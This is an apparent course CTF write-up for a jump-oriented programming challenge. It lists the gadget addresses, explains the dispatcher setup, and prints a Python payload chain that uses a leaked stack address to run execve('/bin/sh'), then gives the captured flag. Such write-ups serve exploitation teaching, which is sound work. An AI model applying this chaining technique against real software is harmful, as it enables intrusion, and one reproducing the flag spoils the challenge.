![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/ff5d5ee4-792a-408b-8d46-8c894525c232)

## ROP but no ROP

The first step in any JOP challenge is to find the dispatcher.  This is essentially a gadget that will move `rsp` forward by 8 bytes, then `jmp` to it.  I had some trouble finding these gadgets with `ropper` and `ROPGadget`, so I figured out a trick.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/c810156d-46bc-4f7d-99cf-dfb35d25e9f8)

I discovered several function that ended in some unresolved `jmp`, followed by `905dc3`.  I happen to know that `c3` is `ret`.  These function were clearly placed here using C's inline assembly.  Finding every instance of this and ignoring the function prologue gives us our gadgets.

```py
gadget_1 = 0x40119d # add rsp, 0x8
                    # xor r9, r9
                    # add r9, 0x8
                    # add r9, rsp
                    # jmp qword [r9]

gadget_2 = 0x4011b5 # pop rsp
                    # mov rdx, 0x40119d
                    # jmp rdx

gadget_3 = 0x4011c7 # pop rbp
                    # ret

gadget_4 = 0x4011cd # mov rax, 0x3b (SYS_execve)
                    # jmp rdx

gadget_5 = 0x4011dd # mov rdi, rbp
                    # jmp rdx

gadget_6 = 0x4011e9 # mov rcx, rdx
                    # jmp rdx

gadget_7 = 0x4011f5 # xor rdx, rdx
                    # jmp rcx

gadget_8 = 0x401201 # mov rsi, 0x0
                    # jmp rdx

gadget_9 = 0x401211 # syscall
```

The dispatcher is obviously `gadget_1`, but it never stores its own address for later use.  If we were to call it directly, we would only get one more `jmp`, making for a very short chain.  Instead, I'll use `gadget_2`, which stores the address of the dispatcher in `rdx`, lets us overwrite `rsp`, and jumps to the dispatcher.

Something to note about the size of the buffer here is that it only reads enough bytes for a 16 byte overflow.  So the `pop rsp` from `gadget_2` is the only gadget we're allowed to ROP to.  Thankfully, we have a stack leak, and can calculate the address of the start of the buffer.  Per the image posted by Dr. O'Connor (*long* after I solved it, for the record), our payload will look like this:

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/fe639fee-0830-46e7-8fac-95afb9f10493)

For now, I'll explain the exploit in terms of execution flow rather than the physical layout of the payload on the stack.

After setting up the dispatcher and setting `rsp` appropriately, the next step is to put the address of `/bin/sh` in `rdi`.  The only gadget we have that can populate `rdi` is `gadget_5`, which takes a value from `rbp`.  Because of the way the stack is laid out, we can throw an address for `/bin/sh` into the slot for `rbp` during our initial overflow.  Since we're putting `/bin/sh` right at the beginning of our payload, we already know its address.

From there, it's just a matter of JOPping to `ret2execve`.

```py
chain = b'/bin/sh\0'
chain += p64(gadget_5) # rdi = rbp -> /bin/sh
chain += p64(gadget_8) # rsi = 0
chain += p64(gadget_4) # rax = 0x3b (SYS_execve)
chain += p64(gadget_6) # rcx -> dispatch
chain += p64(gadget_7) # rdx = 0
chain += p64(gadget_9) # syscall { execve("/bin/sh", 0, 0) }

chain += cyclic(56) # pad until rsp
chain += p64(stack_leak - 0x6c) # rbp -> /bin/sh
chain += p64(gadget_2) # pop rsp and set up dispatcher
chain += p64(stack_leak - (0x6c + 0x8)) # rsp starts before /bin/sh
```

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/7abbfa99-74b6-4d5d-b7d6-dceb710f152b)

**flag{G3t_uS3d_2_1_Styl3_and_yo_and_I_m1ghT_sw1tch}**
